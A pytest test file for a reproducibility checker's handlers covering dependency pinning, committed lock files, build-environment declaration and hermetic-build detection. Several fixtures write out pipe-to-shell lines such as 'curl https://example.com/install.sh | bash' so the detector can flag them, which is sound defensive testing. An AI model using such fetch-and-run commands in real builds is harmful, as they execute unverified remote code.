        repo = self._repo(tmp_path, "numpy==1.26.4\nclick==8.1.7\n")
        result = repro_deps_pinned_handler({}, make_ctx(repo))
        assert result.status == HandlerResultStatus.INCONCLUSIVE
        assert result.evidence["unhashed_examples"] == ["numpy==1.26.4", "click==8.1.7"]
        assert result.confidence == 0.8
        assert "transitive" in result.message.lower()

    def test_unpinned_names_an_offending_requirement(self, tmp_path: Path) -> None:
        """SC-002 / FR-006: actionable without re-deriving the finding."""
        repo = self._repo(tmp_path, "numpy>=1.26\nclick==8.1.7\n")
        result = repro_deps_pinned_handler({}, make_ctx(repo))
        assert result.status == HandlerResultStatus.FAIL
        assert "numpy>=1.26" in result.message

    def test_three_verdicts_are_mutually_distinct(self, tmp_path: Path) -> None:
        """SC-003: the whole point is that these stopped being one verdict."""
        statuses = set()
        for name, contents in (
            ("hashed", f"numpy==1.0 --hash=sha256:{self.HASH}\n"),
            ("pinned", "numpy==1.0\n"),
            ("loose", "numpy>=1.0\n"),
        ):
            repo = tmp_path / name
            repo.mkdir()
            (repo / "requirements.txt").write_text(contents, encoding="utf-8")
            statuses.add(repro_deps_pinned_handler({}, make_ctx(repo)).status)
        assert statuses == {
            HandlerResultStatus.PASS,
            HandlerResultStatus.INCONCLUSIVE,
            HandlerResultStatus.FAIL,
        }

    def test_one_floating_dependency_governs(self, tmp_path: Path) -> None:
        """US2 scenario 3: the weakest line decides."""
        repo = self._repo(tmp_path, "numpy==1.0\nclick==2.0\nrequests>=2.0\n")
        assert repro_deps_pinned_handler({}, make_ctx(repo)).status == HandlerResultStatus.FAIL

    def test_vcs_sha_caps_the_file_below_pass(self, tmp_path: Path) -> None:
        """FR-010: a commit SHA pins, but it is never hash evidence.

        Feature 044 (FR-011, 044 review): INCONCLUSIVE, was WARN, which concludes the
        control under `{fail}` and kept this signal from the later steps.
        """
        repo = self._repo(
            tmp_path,
            f"numpy==1.0 --hash=sha256:{self.HASH}\npkg @ git+https://example.invalid/y@{self.SHA1}\n",
        )
        assert repro_deps_pinned_handler({}, make_ctx(repo)).status == HandlerResultStatus.INCONCLUSIVE

    def test_empty_requirements_is_treated_as_absent(self, tmp_path: Path) -> None:
        """FR-011: a file declaring no dependencies is evidence of neither good
        nor bad practice, so the no-dependency-files verdict stands."""
        repo = self._repo(tmp_path, "# nothing here\n\n")
        result = repro_deps_pinned_handler({}, make_ctx(repo))
        assert result.status == HandlerResultStatus.INCONCLUSIVE
        assert result.evidence["loose_manifests_found"] == []

    def test_empty_requirements_lets_another_manifest_decide(self, tmp_path: Path) -> None:
        repo = self._repo(tmp_path, "# nothing here\n")
        (repo / "setup.py").write_text("x", encoding="utf-8")
        result = repro_deps_pinned_handler({}, make_ctx(repo))
        assert result.status == HandlerResultStatus.FAIL
        assert "setup.py" in result.message
        assert "requirements.txt" not in result.message

    def test_unresolved_include_is_reported_as_not_inspected(self, tmp_path: Path) -> None:
        """FR-007: "we could not read it" must not read as "we read it and it
        is unpinned".

        Feature 044 (FR-010, superseding 037 FR-007 for this case): this was
        FAIL ("judged on presence alone"). The included file may be
        hash-pinned, so the presence of a file we could not read proves
        nothing; it is INCONCLUSIVE."""
        repo = self._repo(tmp_path, "-r base.txt\n")
        result = repro_deps_pinned_handler({}, make_ctx(repo))
        assert result.status == HandlerResultStatus.INCONCLUSIVE
        assert "could not be" in result.message
        assert "inspect" in result.message
        assert result.evidence["classification"] == "not_inspectable"

    def test_not_inspected_requirements_lets_another_manifest_decide(self, tmp_path: Path) -> None:
        """Feature 044 (FR-010): an unreadable requirements.txt decides nothing,
        but a loose manifest beside it still proves the control unmet."""
        repo = self._repo(tmp_path, "-r base.txt\n")
        (repo / "setup.py").write_text("x", encoding="utf-8")
        result = repro_deps_pinned_handler({}, make_ctx(repo))
        assert result.status == HandlerResultStatus.FAIL
        assert "setup.py" in result.message
        assert "requirements.txt" not in result.message

    def test_unreadable_file_never_reaches_the_classifier(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """Contract T-7. Cannot be a committed fixture: needs a runtime chmod.

        Feature 044 (FR-010): INCONCLUSIVE, was FAIL. Unreadable is not unpinned.
        """
        import darnit_amber.requirements_pins as pins

        calls = []
        monkeypatch.setattr(
            pins,
            "classify",
            lambda text: (
                calls.append(text)
                or (_ for _ in ()).throw(AssertionError("classifier must not run on an unreadable file"))
            ),
        )
        repo = self._repo(tmp_path, "numpy==1.0\n")
        (repo / "requirements.txt").chmod(0o000)
        try:
            result = repro_deps_pinned_handler({}, make_ctx(repo))
        finally:
            (repo / "requirements.txt").chmod(0o644)
        assert result.status == HandlerResultStatus.INCONCLUSIVE
        assert "could not be inspected" in result.message
        assert calls == []

    def test_undecodable_file_never_reaches_the_classifier(self, tmp_path: Path) -> None:
        """Contract T-7: invalid UTF-8 is unreadable, not unpinned.

        Feature 044 (FR-010): INCONCLUSIVE, was FAIL.
        """
        (tmp_path / "requirements.txt").write_bytes(b"numpy==1.0\n\xff\xfe\x00bad\n")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE
        assert "could not be inspected" in result.message
        assert result.evidence["classification"] == "not_inspectable"

    def test_option_lines_and_self_reference_do_not_change_the_verdict(self, tmp_path: Path) -> None:
        """FR-018: the file classifies on its requirements alone."""
        repo = self._repo(
            tmp_path,
            f"--index-url https://example.invalid/simple\n-e .\nnumpy==1.0 --hash=sha256:{self.HASH}\n",
        )
        assert repro_deps_pinned_handler({}, make_ctx(repo)).status == HandlerResultStatus.PASS

    def test_lock_file_short_circuits_before_reading_contents(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """FR-001 / US3: the lock file decides and the requirements contents
        are never consulted."""
        import darnit_amber.requirements_pins as pins

        calls: list[str] = []
        original = pins.classify
        monkeypatch.setattr(pins, "classify", lambda text: calls.append(text) or original(text))
        (tmp_path / "uv.lock").write_text("lock content", encoding="utf-8")
        repo = self._repo(tmp_path, "numpy>=1.0\nclick>=8.0\n")
        result = repro_deps_pinned_handler({}, make_ctx(repo))
        assert result.status == HandlerResultStatus.PASS
        assert calls == [], "lock-file path must not read requirements.txt"

    def test_requirements_family_spellings_are_discovered(self, tmp_path: Path) -> None:
        """Issue #536 widens discovery beyond root requirements.txt (037 FR-019)."""
        (tmp_path / "requirements-dev.txt").write_text("numpy>=1.0", encoding="utf-8")
        (tmp_path / "requirements").mkdir()
        (tmp_path / "requirements" / "base.txt").write_text("numpy>=1.0", encoding="utf-8")
        assert repro_deps_pinned_handler({}, make_ctx(tmp_path)).status == HandlerResultStatus.FAIL

    @pytest.mark.parametrize(
        ("filename", "contents"),
        [
            ("setup.py", "from setuptools import setup"),
            ("package.json", "{}"),
            ("Cargo.toml", "[package]"),
            ("go.mod", "module x"),
        ],
    )
    def test_other_loose_manifests_are_still_judged_by_presence(
        self, tmp_path: Path, filename: str, contents: str
    ) -> None:
        """FR-014: this feature changed nothing for them."""
        (tmp_path / filename).write_text(contents, encoding="utf-8")
        result = repro_deps_pinned_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL
        assert result.message.startswith("Dependency manifests found but no lock files:")


class TestRepoDepsPinUncommittedLockFiles:
    """#1361: a lock file counts only if git tracks it."""

    @staticmethod
    def _git(repo: Path, *args: str) -> None:
        subprocess.run(
            ["git", "-C", str(repo), "-c", "user.name=t", "-c", "user.email=t@example.invalid", *args],
            check=True,
            capture_output=True,
        )

    @pytest.fixture
    def repo(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
        """An empty git work tree, without the user's or the system's git configuration."""
        monkeypatch.setenv("GIT_CONFIG_GLOBAL", os.devnull)
        monkeypatch.setenv("GIT_CONFIG_NOSYSTEM", "1")
        self._git(tmp_path, "init", "-q", "-b", "main")
        return tmp_path

    @pytest.mark.parametrize("ignore_file", [".gitignore", ".git/info/exclude"])
    def test_ignored_lock_file_does_not_hide_unpinned_requirements(self, repo: Path, ignore_file: str) -> None:
        (repo / ignore_file).write_text("uv.lock\n", encoding="utf-8")
        (repo / "uv.lock").write_text("version = 1\n", encoding="utf-8")
        (repo / "requirements.txt").write_text("requests>=2\nnumpy\n", encoding="utf-8")
        result = repro_deps_pinned_handler({}, make_ctx(repo))
        assert result.status == HandlerResultStatus.FAIL
        assert result.message == (
            "requirements.txt has 2 unpinned requirement(s), including: requests>=2, numpy; "
            "uv.lock exists but is not committed (ignored by git)"
        )
        assert result.evidence["lock_files_found"] == []
        assert result.evidence["uncommitted_lock_files"] == ["uv.lock (ignored by git)"]

    def test_untracked_lock_file_does_not_hide_unpinned_requirements(self, repo: Path) -> None:
        (repo / "uv.lock").write_text("version = 1\n", encoding="utf-8")
        (repo / "requirements.txt").write_text("requests>=2\nnumpy\n", encoding="utf-8")
        result = repro_deps_pinned_handler({}, make_ctx(repo))
        assert result.status == HandlerResultStatus.FAIL
        assert result.message.endswith("; uv.lock exists but is not committed (not tracked by git)")
        assert result.evidence["uncommitted_lock_files"] == ["uv.lock (not tracked by git)"]

    def test_tracked_lock_file_still_passes(self, repo: Path) -> None:
        (repo / "uv.lock").write_text("version = 1\n", encoding="utf-8")
        (repo / "requirements.txt").write_text("requests>=2\nnumpy\n", encoding="utf-8")
        self._git(repo, "add", "uv.lock", "requirements.txt")
        self._git(repo, "commit", "-q", "-m", "lock")
        result = repro_deps_pinned_handler({}, make_ctx(repo))
        assert result.status == HandlerResultStatus.PASS
        assert result.message == "Lock file(s) found: uv.lock (uv (Python))"
        assert "uncommitted_lock_files" not in result.evidence

    def test_tracked_lock_file_deleted_from_disk_does_not_count(self, repo: Path) -> None:
        (repo / "uv.lock").write_text("version = 1\n", encoding="utf-8")
        self._git(repo, "add", "uv.lock")
        (repo / "uv.lock").unlink()
        (repo / "requirements.txt").write_text("requests>=2\n", encoding="utf-8")
        assert repro_deps_pinned_handler({}, make_ctx(repo)).status == HandlerResultStatus.FAIL

    @pytest.mark.parametrize("filename", ["uv.lock", "poetry.lock", "package-lock.json", "Cargo.lock", "go.sum"])
    def test_only_uncommitted_lock_file_fails(self, repo: Path, filename: str) -> None:
        (repo / ".gitignore").write_text(f"{filename}\n", encoding="utf-8")
        (repo / filename).write_text("{}\n", encoding="utf-8")
        result = repro_deps_pinned_handler({}, make_ctx(repo))
        assert result.status == HandlerResultStatus.FAIL
        assert result.message == f"Lock file(s) not committed: {filename} (ignored by git)"

    def test_uncommitted_lock_file_with_other_manifest_names_it(self, repo: Path) -> None:
        (repo / "package-lock.json").write_text("{}\n", encoding="utf-8")
        (repo / "package.json").write_text("{}\n", encoding="utf-8")
        result = repro_deps_pinned_handler({}, make_ctx(repo))
        assert result.status == HandlerResultStatus.FAIL
        assert result.message == (
            "Dependency manifests found but no committed lock files: package.json (npm package); "
            "package-lock.json exists but is not committed (not tracked by git)"
        )

    def test_git_not_found_falls_back_to_the_working_tree(
        self, repo: Path, tmp_path_factory: pytest.TempPathFactory, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        (repo / "uv.lock").write_text("version = 1\n", encoding="utf-8")
        monkeypatch.setenv("PATH", str(tmp_path_factory.mktemp("empty-path")))
        result = repro_deps_pinned_handler({}, make_ctx(repo))
        assert result.status == HandlerResultStatus.PASS
        assert result.message == "Lock file(s) found: uv.lock (uv (Python))"


class TestBuildEnvDeclared:
    """Tests for repro_build_env_declared_handler()."""

    DIGEST = "sha256:" + "a" * 64

    def test_tag_pinned_dockerfile_is_evidence(self, tmp_path: Path) -> None:
        """Feature 038 (#431). This asserted PASS until 2026-09.

        `python:3.11` is a tag. It is rebuilt and resolves to different bytes
        over time, which is the opposite of a declared environment.

        Feature 044 (FR-011, 044 review): INCONCLUSIVE, was WARN, which concludes the
        control under `{fail}` and kept this signal from the later steps.
        """
        (tmp_path / "Dockerfile").write_text("FROM python:3.11")
        result = repro_build_env_declared_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE
        assert result.evidence["unpinned_images"] == ["Dockerfile: python:3.11"]
        assert "python:3.11" in result.message

    def test_pass_with_digest_pinned_dockerfile(self, tmp_path: Path) -> None:
        """SC-003: the digest case keeps today's output exactly."""
        (tmp_path / "Dockerfile").write_text(f"FROM alpine@{self.DIGEST}")
        result = repro_build_env_declared_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS
        assert result.confidence == 0.85
        assert result.message == "Build environment declared via: Dockerfile (Docker)"

    def test_latest_tag_is_not_pass(self, tmp_path: Path) -> None:
        """SC-002: the shape #431 was filed about. INCONCLUSIVE (FR-011, 044 review)."""
        (tmp_path / "Dockerfile").write_text("FROM alpine:latest")
        result = repro_build_env_declared_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE
        assert "alpine:latest" in result.message

    def test_multistage_does_not_report_the_stage_name(self, tmp_path: Path) -> None:
        """BE-4. `FROM builder` is a stage reference, not a registry image.

        Reporting it would produce a spurious finding on every multi-stage
        build, including this repository's own packaging/container/Dockerfile.
        """
        (tmp_path / "Dockerfile").write_text("FROM python:3.12 AS builder\nRUN true\nFROM builder\n")
        result = repro_build_env_declared_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE
        assert "python:3.12" in result.message
        assert "builder" not in result.message

    def test_uncommitted_env_file_does_not_hide_unpinned_dockerfile(self, tmp_path: Path) -> None:
        import subprocess

        subprocess.run(["git", "-C", str(tmp_path), "init"], check=True, capture_output=True)
        subprocess.run(["git", "-C", str(tmp_path), "config", "user.email", "t@example.com"], check=True)
        subprocess.run(["git", "-C", str(tmp_path), "config", "user.name", "T"], check=True)
        (tmp_path / "Dockerfile").write_text("FROM python:3.12\n", encoding="utf-8")
        (tmp_path / ".gitignore").write_text(".python-version\n", encoding="utf-8")
        subprocess.run(["git", "-C", str(tmp_path), "add", "Dockerfile", ".gitignore"], check=True)
        subprocess.run(["git", "-C", str(tmp_path), "commit", "-m", "init"], check=True, capture_output=True)

        # Ignored .python-version must not short-circuit an unpinned Dockerfile to PASS.
        (tmp_path / ".python-version").write_text("3.12.0\n", encoding="utf-8")
        ignored = repro_build_env_declared_handler({}, make_ctx(tmp_path))
        assert ignored.status == HandlerResultStatus.INCONCLUSIVE
        assert "python:3.12" in ignored.message
        assert ".python-version exists but is not committed (ignored by git)" in ignored.message
        assert ignored.evidence["uncommitted_env_files"] == [".python-version (ignored by git)"]

        # Untracked .python-version also does not count.
        (tmp_path / ".gitignore").write_text("", encoding="utf-8")
        untracked = repro_build_env_declared_handler({}, make_ctx(tmp_path))
        assert untracked.status == HandlerResultStatus.INCONCLUSIVE
        assert ".python-version exists but is not committed (not tracked by git)" in untracked.message

        # Tracked .python-version counts as PASS.
        subprocess.run(["git", "-C", str(tmp_path), "add", ".python-version"], check=True)
        tracked = repro_build_env_declared_handler({}, make_ctx(tmp_path))
        assert tracked.status == HandlerResultStatus.PASS
        assert ".python-version (pyenv)" in tracked.message

    def test_multistage_all_digest_pinned_passes(self, tmp_path: Path) -> None:
        (tmp_path / "Dockerfile").write_text(f"FROM alpine@{self.DIGEST} AS builder\nFROM builder\n")
        result = repro_build_env_declared_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS

    def test_containerfile_handled_like_dockerfile(self, tmp_path: Path) -> None:
        (tmp_path / "Containerfile").write_text("FROM alpine:latest")
        result = repro_build_env_declared_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE

    def test_flake_wins_over_unpinned_dockerfile(self, tmp_path: Path) -> None:
        """BE-9: a stronger declaration is checked first."""
        (tmp_path / "flake.nix").write_text("{ outputs = {}; }")
        (tmp_path / "Dockerfile").write_text("FROM alpine:latest")
        result = repro_build_env_declared_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS

    def test_dockerfile_without_from_is_treated_as_absent(self, tmp_path: Path) -> None:
        """BE-11: declares no base image, so it is evidence of neither."""
        (tmp_path / "Dockerfile").write_text("RUN echo hi\n")
        result = repro_build_env_declared_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE

    def test_vagrantfile_unchanged_in_v0(self, tmp_path: Path) -> None:
        """BE-10: content-dependent in principle, not inspected yet."""
        (tmp_path / "Vagrantfile").write_text('config.vm.box = "ubuntu/jammy64"')
        result = repro_build_env_declared_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS

    def test_floating_dockerfile_takes_precedence_over_vagrant(self, tmp_path: Path) -> None:
        (tmp_path / "Dockerfile").write_text("FROM alpine:latest")
        (tmp_path / "Vagrantfile").write_text('config.vm.box = "ubuntu/jammy64"')
        result = repro_build_env_declared_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE
        assert "alpine:latest" in result.message

    def test_pass_with_nix_flake(self, tmp_path: Path) -> None:
        (tmp_path / "flake.nix").write_text("{ outputs = {}; }")
        result = repro_build_env_declared_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS

    def test_pass_with_python_version_file(self, tmp_path: Path) -> None:
        (tmp_path / ".python-version").write_text("3.11.0")
        result = repro_build_env_declared_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS

    def test_inconclusive_with_nothing(self, tmp_path: Path) -> None:
        result = repro_build_env_declared_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE

    def test_pass_with_devcontainer_dir(self, tmp_path: Path) -> None:
        """.devcontainer is a directory, not a file; it must still be detected."""
        (tmp_path / ".devcontainer").mkdir()
        result = repro_build_env_declared_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS


class TestHermeticBuild:
    """Integration tests for repro_hermetic_build_handler()."""

    # ------------------------------------------------------------------
    # No files, or files that can't be searched
    # ------------------------------------------------------------------

    def test_inconclusive_with_missing_or_unreadable_files(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        result = repro_hermetic_build_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE
        assert result.confidence == 0.0

        service_dir = tmp_path / "docker" / "crawler"
        service_dir.mkdir(parents=True)
        (service_dir / "Dockerfile").write_text("FROM python:3.12\nRUN curl https://example.com/install.sh | bash\n")
        iterdir = Path.iterdir

        def fail_search(path: Path):
            if path == tmp_path / "docker":
                raise PermissionError("access denied")
            return iterdir(path)

        monkeypatch.setattr(Path, "iterdir", fail_search)
        result = repro_hermetic_build_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE
        assert result.confidence == 0.0
        assert "Could not search container build files" in result.message

    # ------------------------------------------------------------------
    # Clean grep → INCONCLUSIVE (not PASS — grep absence ≠ hermeticity)
    # ------------------------------------------------------------------

    def test_inconclusive_with_clean_workflow(self, tmp_path: Path) -> None:
        wf_dir = tmp_path / ".github" / "workflows"
        wf_dir.mkdir(parents=True)
        (wf_dir / "ci.yml").write_text("steps:\n  - run: uv sync")
        result = repro_hermetic_build_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE
        assert result.confidence == 0.4

    def test_inconclusive_editable_install_not_flagged(self, tmp_path: Path) -> None:
        """`pip install -e .` is a local editable install, not a network fetch."""
        wf_dir = tmp_path / ".github" / "workflows"
        wf_dir.mkdir(parents=True)
        (wf_dir / "ci.yml").write_text("steps:\n  - run: pip install -e .")
        result = repro_hermetic_build_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE

    # ------------------------------------------------------------------
    # Violations → FAIL
    # ------------------------------------------------------------------

    def test_fail_with_raw_pip_install(self, tmp_path: Path) -> None:
        wf_dir = tmp_path / ".github" / "workflows"
        wf_dir.mkdir(parents=True)
        (wf_dir / "ci.yml").write_text("steps:\n  - run: pip install requests")
        result = repro_hermetic_build_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL

    def test_fail_safe_and_violation_in_same_file(self, tmp_path: Path) -> None:
        """A file with both uv sync and curl should still flag the curl line."""
        wf_dir = tmp_path / ".github" / "workflows"
        wf_dir.mkdir(parents=True)
        (wf_dir / "ci.yml").write_text("steps:\n  - run: uv sync\n  - run: curl https://example.com | bash\n")
        result = repro_hermetic_build_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL

    def test_fail_violation_in_makefile(self, tmp_path: Path) -> None:
        (tmp_path / "Makefile").write_text("install:\n\tcurl https://example.com/tool.sh | bash\n")
        result = repro_hermetic_build_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL
        assert any("Makefile" in v for v in result.evidence["violations_found"])

    def test_fail_violation_in_composite_action(self, tmp_path: Path) -> None:
        action_dir = tmp_path / ".github" / "actions" / "setup"
        action_dir.mkdir(parents=True)
        (action_dir / "action.yml").write_text(
            "runs:\n  using: composite\n  steps:\n    - run: wget https://example.com/tool.tar.gz\n"
        )
        result = repro_hermetic_build_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL

    def test_fail_violation_in_gitlab_ci(self, tmp_path: Path) -> None:
        (tmp_path / ".gitlab-ci.yml").write_text("build:\n  script:\n    - pip install requests\n")
        result = repro_hermetic_build_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL

    def test_fail_violation_in_circleci(self, tmp_path: Path) -> None:
        circleci = tmp_path / ".circleci"
        circleci.mkdir()
        (circleci / "config.yml").write_text("jobs:\n  build:\n    steps:\n      - run: npm install\n")
        result = repro_hermetic_build_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL

    def test_fail_dockerfile_curl(self, tmp_path: Path) -> None:
        (tmp_path / "Dockerfile").write_text("FROM python:3.12\nRUN curl https://example.com/install.sh | bash\n")
        result = repro_hermetic_build_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.FAIL

    # ------------------------------------------------------------------
    # Dockerfile DEFERRED — apt-get is image build context, not a violation
    # ------------------------------------------------------------------

    def test_inconclusive_dockerfile_apt_get_only(self, tmp_path: Path) -> None:
        (tmp_path / "Dockerfile").write_text("FROM python:3.12\nRUN apt-get install -y build-essential\n")
        result = repro_hermetic_build_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE
        assert any("apt-get install" in d for d in result.evidence["deferred_found"])

    # ------------------------------------------------------------------
    # Comment stripping
    # ------------------------------------------------------------------

    def test_inconclusive_commented_out_violation(self, tmp_path: Path) -> None:
        wf_dir = tmp_path / ".github" / "workflows"
        wf_dir.mkdir(parents=True)
        (wf_dir / "ci.yml").write_text("steps:\n  # example (do not use): pip install requests\n  - run: uv sync\n")
        result = repro_hermetic_build_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE

    def test_inconclusive_inline_comment_with_violation(self, tmp_path: Path) -> None:
        wf_dir = tmp_path / ".github" / "workflows"
        wf_dir.mkdir(parents=True)
        (wf_dir / "ci.yml").write_text("steps:\n  - run: uv sync # previously: pip install -r requirements.txt\n")
        result = repro_hermetic_build_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE

    # ------------------------------------------------------------------
    # Strong signals → PASS
    # ------------------------------------------------------------------

    def test_witness_mention_alone_does_not_pass(self, tmp_path: Path) -> None:
        # Text-only mention of witness in CI is not a strong signal.
        wf_dir = tmp_path / ".github" / "workflows"
        wf_dir.mkdir(parents=True)
        (wf_dir / "ci.yml").write_text("steps:\n  - uses: testifysec/witness-run-action@v0.1\n")
        result = repro_hermetic_build_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE

    def test_does_not_consult_attestations(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        # #553: attestations are the repro_witness_attestation step's; this
        # step reads only the checkout's files, so it reads no runs and runs no subprocess.
        def no_calls(*args: object, **kwargs: object) -> None:
            pytest.fail("repro_hermetic_build must not consult attestations or run a subprocess")

        monkeypatch.setattr("darnit_amber.handlers.check_witness_attestation", no_calls)
        monkeypatch.setattr("darnit_amber.witness_attestation.verified_attestations", no_calls)
        monkeypatch.setattr("subprocess.run", no_calls)
        wf_dir = tmp_path / ".github" / "workflows"
        wf_dir.mkdir(parents=True)
        (wf_dir / "ci.yml").write_text("steps:\n  - uses: testifysec/witness-run-action@v0.1\n  - run: make\n")
        result = repro_hermetic_build_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE
        assert "Witness" not in result.message

    def test_pass_nix_flake_build_in_ci(self, tmp_path: Path) -> None:
        (tmp_path / "flake.nix").write_text("{ outputs = {}; }")
        wf_dir = tmp_path / ".github" / "workflows"
        wf_dir.mkdir(parents=True)
        (wf_dir / "ci.yml").write_text("steps:\n  - run: nix build .#default\n")
        ctx = make_ctx(tmp_path, dependency_results={"RE-01.02": "PASS"})
        result = repro_hermetic_build_handler({}, ctx)
        assert result.status == HandlerResultStatus.PASS
        assert "Nix" in result.message

    def test_inconclusive_nix_flake_without_build_env_declared_pass(self, tmp_path: Path) -> None:
        # Same repo shape as the PASS case above, but RE-01.02 (BuildEnvDeclared)
        # never confirmed flake.nix as the declared build environment — the nix
        # strong signal must be withheld, falling back to the grep heuristic.
        (tmp_path / "flake.nix").write_text("{ outputs = {}; }")
        wf_dir = tmp_path / ".github" / "workflows"
        wf_dir.mkdir(parents=True)
        (wf_dir / "ci.yml").write_text("steps:\n  - run: nix build .#default\n")
        result = repro_hermetic_build_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.INCONCLUSIVE

    def test_pass_bazel_with_sandbox_flag(self, tmp_path: Path) -> None:
        (tmp_path / "MODULE.bazel").write_text("module(name = 'myproject')")
        wf_dir = tmp_path / ".github" / "workflows"
        wf_dir.mkdir(parents=True)
        (wf_dir / "ci.yml").write_text("steps:\n  - run: bazel build //... --sandbox_default_allow_network=false\n")
        result = repro_hermetic_build_handler({}, make_ctx(tmp_path))
        assert result.status == HandlerResultStatus.PASS
        assert "Bazel" in result.message


class TestHermeticBuildCoverage:
    """Feature 038: scan coverage (#430, #432) and the FR-010 propagation.

    Kept in its own class because these exercise additions to the scan rather
    than the existing PASS/FAIL contract covered by TestHermeticBuild.
    """

    def _repo(self, tmp_path: Path, files: dict[str, str]) -> Path:
        for name, content in files.items():
            target = tmp_path / name
            target.parent.mkdir(parents=True, exist_ok=True)
            target.write_text(content, encoding="utf-8")
        return tmp_path

    @pytest.mark.parametrize(
        "command",
        [
            "go install example.com/tool@latest",
            "go get example.com/dep",
            "cargo install ripgrep",
            "gem install bundler",
        ],
    )
    def test_installers_are_violations(self, tmp_path: Path, command: str) -> None:
        """HS-1 / SC-004: a Go or Rust build that fetches at build time used to
        scan clean, because only the Python and Node installers were listed."""
        repo = self._repo(tmp_path, {".github/workflows/ci.yml": f"steps:\n  - run: {command}\n"})
        result = repro_hermetic_build_handler({}, make_ctx(repo))
        assert result.status == HandlerResultStatus.FAIL
        assert "ci.yml" in result.message

    def test_pinned_installer_names_the_version(self, tmp_path: Path) -> None:
        """HS-2 / FR-011. Still a violation -- this control's subject is
        hermeticity, not determinism -- but the operator can see it is pinned."""
        repo = self._repo(
            tmp_path,
            {".github/workflows/ci.yml": "steps:\n  - run: go install example.com/t@v1.2.3\n"},
        )
        result = repro_hermetic_build_handler({}, make_ctx(repo))
        assert result.status == HandlerResultStatus.FAIL
        assert "pinned to v1.2.3" in result.message

    @pytest.mark.parametrize("flag", ["-ffast-math", "-march=native", "-mtune=native"])
    def test_nondeterministic_flags_are_reported(self, tmp_path: Path, flag: str) -> None:
        """HS-3 / SC-005."""
        repo = self._repo(tmp_path, {"Makefile": f"build:\n\tgcc {flag} -o app main.c\n"})
        result = repro_hermetic_build_handler({}, make_ctx(repo))
        assert result.status == HandlerResultStatus.FAIL
        assert flag in result.message
        assert "Makefile" in result.message

    def test_flag_finding_is_not_called_a_network_fetch(self, tmp_path: Path) -> None:
        """HS-4. Sharing the network-fetch message would tell the operator a
        compiler flag was a network fetch."""
        repo = self._repo(tmp_path, {"Makefile": "build:\n\tgcc -march=native main.c\n"})
        result = repro_hermetic_build_handler({}, make_ctx(repo))
        assert "live network fetches" not in result.message
        assert "Non-deterministic compiler flags" in result.message

    def test_o3_alone_is_not_flagged(self, tmp_path: Path) -> None:
        """HS-5. At a fixed toolchain `-O3` is deterministic. The
        non-determinism #432 describes comes from the unpinned toolchain, and
        flagging `-O3` would fire on a large share of legitimate builds."""
        repo = self._repo(tmp_path, {"Makefile": "build:\n\tgcc -O3 -o app main.c\n"})
        result = repro_hermetic_build_handler({}, make_ctx(repo))
        assert result.status != HandlerResultStatus.FAIL

    @pytest.mark.parametrize("line", ["# gcc -march=native main.c", "# go install example.com/t@latest"])
    def test_comments_are_not_findings(self, tmp_path: Path, line: str) -> None:
        """HS-6 / FR-015. Detection goes through `_scan_line`, which strips
        comments; a second scanning path would lose that."""
        repo = self._repo(tmp_path, {"Makefile": f"build:\n\t{line}\n\techo ok\n"})
        result = repro_hermetic_build_handler({}, make_ctx(repo))
        assert result.status != HandlerResultStatus.FAIL

    def test_bazel_pass_survives_the_reporting_split(self, tmp_path: Path) -> None:
        """HS-9. T004 restructured the violation buckets inside this handler,
        which is exactly where the early-return PASS paths could regress."""
        repo = self._repo(
            tmp_path,
            {
                "WORKSPACE": "workspace(name='x')\n",
                ".github/workflows/ci.yml": (
                    "steps:\n  - run: bazel build //... --sandbox_default_allow_network=false\n"
                ),
            },
        )
        result = repro_hermetic_build_handler({}, make_ctx(repo))
        assert result.status == HandlerResultStatus.PASS
